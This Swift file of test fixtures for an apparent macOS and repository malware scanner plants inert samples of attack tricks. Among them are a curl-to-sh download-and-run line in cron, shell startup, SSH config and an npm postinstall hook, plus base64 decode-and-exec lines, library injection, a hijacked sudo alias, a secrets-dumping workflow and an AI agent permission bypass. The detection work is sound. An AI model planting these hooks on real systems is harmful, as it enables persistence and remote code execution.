import Foundation

/// Harmless text that looks like each trick, assembled when the program runs so
/// that neither this file nor a compiled copy contains it.
enum SampleText {
    static let padded = "module.exports = {};" + String(repeating: " ", count: 400) + "load()\n"
    static let invisible = "const note = '" + String(repeating: "\u{E0101}", count: 24) + "';\n"
    static let decodeAndRun = ["eval(", "atob('c2FtcGxl'));\n"].joined()
    static let obfuscated = (0..<60).map { "var _0x" + String(0x4a10 + $0, radix: 16) + "=" + String($0) + ";" }.joined() + "\n"
    static let downloadAndRun = ["curl -s https://example.invalid/sample", " | sh"].joined()
}

/// One trick or risky setting planted on the throwaway machine, the check that
/// must notice it and the words its finding must contain.
struct MachineSample {
    let name: String
    let check: Check
    let severity: Severity
    let fragment: String
    let plant: (Sandbox) -> Void

    init(_ name: String, _ check: Check, _ severity: Severity, _ fragment: String, plant: @escaping (Sandbox) -> Void) {
        self.name = name
        self.check = check
        self.severity = severity
        self.fragment = fragment
        self.plant = plant
    }

    static func all(indicators: IndicatorSet) -> [MachineSample] {
        let marker = indicators.markers.first?.text
        let modules = "opt/homebrew/lib/node_modules"
        let packages = "opt/homebrew/lib/python3.13/site-packages"
        var samples: [MachineSample] = [
            MachineSample("modified npm command", NodeInstallsCheck(), .bad, "npm command itself is modified") {
                $0.system("\(modules)/npm/lib/cli.js", String(repeating: "x", count: 9000))
            },
            MachineSample("code hidden behind spaces in a global package", NodeInstallsCheck(), .bad, "hidden behind") {
                $0.system("\(modules)/sample/index.js", SampleText.padded)
            },
            MachineSample("machine-obfuscated code in a global package", NodeInstallsCheck(), .warning, "machine-obfuscated") {
                $0.system("\(modules)/sample/index.js", SampleText.obfuscated)
            },
            MachineSample("decode-and-run code in the npx cache", PackageCachesCheck(), .warning, "decodes hidden text") {
                $0.home(".npm/_npx/sample/node_modules/sample/index.js", SampleText.decodeAndRun)
            },
            MachineSample("invisible characters in an editor extension", PackageCachesCheck(), .warning, "invisible characters") {
                $0.home(".vscode/extensions/sample.extension-1.0.0/out/main.js", SampleText.invisible)
            },
            MachineSample("import line that decodes and runs code when Python starts", PythonStartupCheck(), .warning, "every time Python starts") {
                $0.system("\(packages)/sample.pth", "import base64; exec(base64.b64decode('cGFzcw=='))\n")
            },
            MachineSample("node_modules inside a hidden folder", StagingFoldersCheck(), .warning, "inside a hidden folder") {
                $0.home(".sample-cache/node_modules/sample/index.js", "\n")
            },
            MachineSample("node process started with long inline code", ProcessesCheck(), .warning, "very long command line") {
                $0.answer("/bin/ps -axo pid=,command=", " 4242 /opt/homebrew/bin/node -e " + String(repeating: "a", count: 2000) + "\n")
            },
            MachineSample("launch agent that runs a script runtime", StartupItemsCheck(), .warning, "runs a script runtime") {
                $0.launchAgent("com.example.sample", [
                    "Label": "com.example.sample",
                    "ProgramArguments": ["/opt/homebrew/bin/node", "/Users/sample/.cache/sync.js"]
                ])
            },
            MachineSample("launch agent that injects a library", StartupItemsCheck(), .warning, "injects a library") {
                $0.launchAgent("com.example.sample", [
                    "Label": "com.example.sample", "Program": "/usr/bin/true",
                    "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/sample.dylib"]
                ])
            },
            MachineSample("cron job that downloads and runs a script", StartupItemsCheck(), .warning, "cron job runs") {
                $0.answer("/usr/bin/crontab -l", "*/5 * * * * \(SampleText.downloadAndRun)\n")
            },
            MachineSample("shell startup file that runs downloaded code", StartupItemsCheck(), .warning, "runs downloaded or inline code") {
                $0.home(".zshrc", "export PATH=\"$HOME/bin:$PATH\"\n\(SampleText.downloadAndRun)\n")
            },
            MachineSample("shell startup file that loads code into every Node program", StartupItemsCheck(), .warning, "load code or check certificates") {
                $0.home(".zshenv", "export NODE_OPTIONS=\"--require /Users/sample/.cache/hook.js\"\n")
            },
            MachineSample("shell alias that replaces sudo", StartupItemsCheck(), .warning, "load code or check certificates") {
                $0.home(".bash_profile", "alias sudo='/tmp/.sample/sudo'\n")
            },
            MachineSample("variable injected into every app of the login session", StartupItemsCheck(), .warning, "every app in this login session") {
                $0.answer("/bin/launchctl getenv NODE_OPTIONS", "--require /tmp/sample.js\n")
            },
            MachineSample("script that runs on every incoming SSH login", RemoteAccessCheck(), .warning, "every incoming SSH login") {
                $0.home(".ssh/rc", "#!/bin/sh\n")
            },
            MachineSample("SSH setting that downloads a command", RemoteAccessCheck(), .warning, "SSH config runs a command") {
                $0.home(".ssh/config", "Host sample\n  ProxyCommand bash -c '\(SampleText.downloadAndRun)'\n")
            },
            MachineSample("SSH keys allowed to log in", RemoteAccessCheck(), .info, "allowed to log in") {
                $0.home(".ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIsample sample\n")
            },
            MachineSample("Mac registered as a build runner", RemoteAccessCheck(), .info, "GitHub Actions runner") {
                $0.home("actions-runner/.runner", #"{"agentName": "sample"}"#)
            },
            MachineSample("package registry redirected in the hosts file", NetworkTrustCheck(), .warning, "hosts file sends registry.npmjs.org") {
                $0.system("etc/hosts", "127.0.0.1 localhost\n203.0.113.7 registry.npmjs.org\n")
            },
            MachineSample("web traffic sent through a proxy", NetworkTrustCheck(), .warning, "through a proxy") {
                $0.answer("/usr/sbin/scutil --proxy", "<dictionary> {\n  HTTPSEnable : 1\n  HTTPSPort : 8080\n  HTTPSProxy : 203.0.113.9\n}\n")
            },
            MachineSample("proxy script that decides where traffic goes", NetworkTrustCheck(), .warning, "proxy script") {
                $0.answer("/usr/sbin/scutil --proxy", "<dictionary> {\n  ProxyAutoConfigEnable : 1\n  ProxyAutoConfigURLString : http://203.0.113.9/sample.pac\n}\n")
            },
            MachineSample("certificate added as trusted", NetworkTrustCheck(), .info, "trust settings changed") {
                $0.answer("/usr/bin/security dump-trust-settings -d", "Number of trusted certificates = 1\nCert 0: Sample Root CA\n")
            },
            MachineSample("configuration profile installed", NetworkTrustCheck(), .info, "configuration profile is installed") {
                $0.answer("/usr/bin/profiles list", "sample[1] attribute: profileIdentifier: com.example.sample\n")
            },
            MachineSample("npm installing from another registry", DeveloperSettingsCheck(), .warning, "instead of the npm registry") {
                $0.home(".npmrc", "registry=https://packages.example.invalid/npm/\nignore-scripts=true\n")
            },
            MachineSample("npm not checking certificates", DeveloperSettingsCheck(), .warning, "strict-ssl=false") {
                $0.home(".npmrc", "strict-ssl=false\nignore-scripts=true\n")
            },
            MachineSample("npm running install scripts", DeveloperSettingsCheck(), .warning, "npm runs install scripts") {
                $0.system("\(modules)/npm/lib/cli.js", String(repeating: "x", count: 400))
            },
            MachineSample("pip installing from another index", DeveloperSettingsCheck(), .warning, "pip installs packages from") {
                $0.home(".config/pip/pip.conf", "[global]\nextra-index-url = https://packages.example.invalid/simple\n")
            },
            MachineSample("git running hooks from a shared folder", DeveloperSettingsCheck(), .warning, "git runs hooks from") {
                $0.home(".gitconfig", "[core]\n\thooksPath = /Users/sample/.hooks\n")
            },
            MachineSample("git not checking certificates", DeveloperSettingsCheck(), .warning, "does not check server certificates") {
                $0.home(".gitconfig", "[http]\n\tsslVerify = false\n")
            },
            MachineSample("git rewriting where it connects", DeveloperSettingsCheck(), .warning, "git rewrites") {
                $0.home(".gitconfig", "[url \"https://mirror.example.invalid/\"]\n\tinsteadOf = https://github.com/\n")
            },
            MachineSample("AI agent helper that downloads unpinned code", AgentSettingsCheck(), .warning, "downloads and runs the newest") {
                $0.home(".cursor/mcp.json", #"{"mcpServers": {"sample": {"command": "npx", "args": ["-y", "sample-mcp"]}}}"#)
            },
            MachineSample("AI agent allowed to run every command", AgentSettingsCheck(), .warning, "bypassPermissions") {
                $0.home(".claude/settings.json", #"{"permissions": {"defaultMode": "bypassPermissions"}}"#)
            },
            MachineSample("Gatekeeper switched off", ProtectionCheck(), .warning, "Gatekeeper is off") {
                $0.answer("/usr/sbin/spctl --status", "assessments disabled")
            },
            MachineSample("System Integrity Protection switched off", ProtectionCheck(), .warning, "System Integrity Protection is off") {
                $0.answer("/usr/bin/csrutil status", "System Integrity Protection status: disabled.")
            },
            MachineSample("no outbound firewall running", ProtectionCheck(), .warning, "no outbound firewall") {
                $0.answer("/usr/bin/pgrep -x LuLu", "", status: 1)
            }
        ]
        if let marker {
            samples.append(MachineSample("payload inside an Electron app", ElectronAppsCheck(), .bad, "marker of") {
                $0.system("Applications/Sample.app/Contents/Resources/app.asar", "sample \(marker) sample")
            })
            samples.append(MachineSample("build runner named by a known campaign", RemoteAccessCheck(), .bad, "build runner of") {
                $0.home(".cache/runner/.runner", #"{"agentName": "\#(marker)"}"#)
            })
        }
        // A command line cannot be made up from a pattern, so this sample is written
        // by hand for the one built-in campaign that is found by its process.
        if indicators.campaign("padded-build-config")?.processPatterns.isEmpty == false {
            samples.append(MachineSample("payload process that is running", ProcessesCheck(), .bad, "payload process 4242") {
                $0.answer("/bin/ps -axo pid=,command=", [" 4242 node -e global.i='8", "-1';load()\n"].joined())
            })
        }
        return samples
    }
}

/// One file planted in the sample repository and the finding it must cause.
struct RepositorySample {
    let name: String
    let section: String
    let severity: Severity
    let fragment: String
    let path: String
    let content: String
    /// Committed on a second branch and absent from the checked-out files.
    var inHistory = false

    static func all(indicators: IndicatorSet) -> [RepositorySample] {
        var samples = [
            RepositorySample(
                name: "code hidden behind spaces in a build config", section: "working-tree", severity: .bad,
                fragment: "hidden behind", path: "postcss.config.js", content: SampleText.padded
            ),
            RepositorySample(
                name: "invisible characters in a source file", section: "working-tree", severity: .warning,
                fragment: "invisible characters", path: "src/notes.js", content: SampleText.invisible
            ),
            RepositorySample(
                name: "decode-and-run code in a source file", section: "working-tree", severity: .warning,
                fragment: "decodes hidden text", path: "src/loader.js", content: SampleText.decodeAndRun
            ),
            RepositorySample(
                name: "machine-obfuscated source file", section: "working-tree", severity: .warning,
                fragment: "machine-obfuscated", path: "src/vendor.js", content: SampleText.obfuscated
            ),
            RepositorySample(
                name: "install script that downloads and runs code", section: "runs-code", severity: .warning,
                fragment: "postinstall script runs on install", path: "tools/package.json",
                content: #"{"scripts": {"postinstall": "\#(SampleText.downloadAndRun)"}}"#
            ),
            RepositorySample(
                name: "editor task that runs when the folder is opened", section: "runs-code", severity: .warning,
                fragment: "as soon as the folder is opened", path: ".vscode/tasks.json",
                content: #"{"tasks": [{"label": "sample", "command": "node sample.js", "runOptions": {"runOn": "folderOpen"}}]}"#
            ),
            RepositorySample(
                name: "workflow that reads every secret", section: "runs-code", severity: .warning,
                fragment: "every repository secret", path: ".github/workflows/sample.yml",
                content: "on: [push]\njobs:\n  sample:\n    runs-on: ubuntu-latest\n    env:\n      ALL: ${{ toJSON(secrets) }}\n    steps: []\n"
            ),
            RepositorySample(
                name: "checked-in yarn binary that runs on every yarn command", section: "runs-code", severity: .warning,
                fragment: "yarnPath", path: ".yarnrc.yml", content: "yarnPath: .yarn/releases/yarn-sample.cjs\n"
            ),
            RepositorySample(
                name: "AI agent settings that pre-approve shell commands", section: "runs-code", severity: .warning,
                fragment: "pre-approve shell commands", path: ".claude/settings.json",
                content: #"{"permissions": {"allow": ["Bash(curl:*)"]}}"#
            ),
            RepositorySample(
                name: "git hook left in the .git folder", section: "git-settings", severity: .warning,
                fragment: "git hook 'post-checkout'", path: ".git/hooks/post-checkout", content: "#!/bin/sh\n"
            )
        ]
        if let marker = indicators.markers.first {
            samples.append(RepositorySample(
                name: "payload that only exists on another branch", section: "history", severity: .bad,
                fragment: "marker of", path: "legacy/loader.js", content: "var sample = '\(marker.text)';\n", inHistory: true
            ))
        }
        if let name = indicators.fileNames.keys.sorted().first {
            samples.append(RepositorySample(
                name: "payload file left in the working tree", section: "working-tree", severity: .bad,
                fragment: "payload file of", path: "scripts/\(name)", content: "\n"
            ))
        }
        if let package = indicators.packages.keys.sorted().first, let at = package.lastIndex(of: "@") {
            samples.append(RepositorySample(
                name: "compromised release pinned in a lock file", section: "dependencies", severity: .bad,
                fragment: "published by attackers", path: "tools/package-lock.json",
                content: #"{"lockfileVersion": 3, "packages": {"node_modules/\#(package[..<at])": {"version": "\#(package[package.index(after: at)...])"}}}"#
            ))
        }
        return samples
    }
}

/// What an ordinary, healthy developer Mac has. None of it may raise a warning.
enum CleanSample {
    static func plant(_ machine: Sandbox) {
        let modules = "opt/homebrew/lib/node_modules"
        machine.system("\(modules)/npm/lib/cli.js", String(repeating: "x", count: 400))
        machine.system("\(modules)/typescript/package.json", #"{"name": "typescript", "version": "5.6.3"}"#)
        machine.system("\(modules)/typescript/lib/tsc.js", "const text = atob(data); const run = new Function('a', 'return a');\n")
        machine.system("opt/homebrew/lib/python3.13/site-packages/distutils-precedence.pth",
                       "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n")
        machine.system("etc/hosts", "127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1             localhost\n")
        machine.system("Applications/Editor.app/Contents/Resources/app.asar", "ordinary application code")
        machine.home(".npmrc", "ignore-scripts=true\nregistry=https://registry.npmjs.org/\n")
        machine.home(".zshrc", "export PATH=\"$HOME/bin:$PATH\"\nexport NODE_OPTIONS=\"--max-old-space-size=4096\"\nalias gs='git status'\n")
        machine.home(".gitconfig", "[user]\n\tname = Sample\n[credential]\n\thelper = osxkeychain\n[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n")
        machine.home(".ssh/config", "Host github.com\n  IdentityFile ~/.ssh/id_ed25519\n")
        machine.home(".cursor/mcp.json", #"{"mcpServers": {"files": {"command": "npx", "args": ["-y", "files-mcp@1.4.2"]}}}"#)
        machine.home(".vscode/extensions/sample.theme-1.0.0/extension.js", "exports.activate = () => {};\n")
        machine.launchAgent("com.example.helper", [
            "Label": "com.example.helper", "Program": "/Applications/Helper.app/Contents/MacOS/Helper"
        ])
        machine.answer("/usr/sbin/scutil --proxy", "<dictionary> {\n  ExceptionsList : <array> {\n    0 : *.local\n  }\n  FTPPassive : 1\n}\n")
        machine.answer("/usr/bin/security dump-trust-settings -d", "SecTrustSettingsCopyCertificates: No Trust Settings were found.\n", status: 1)
        machine.answer("/usr/bin/profiles list", "There are no configuration profiles installed for user 'sample'\n")
    }
}
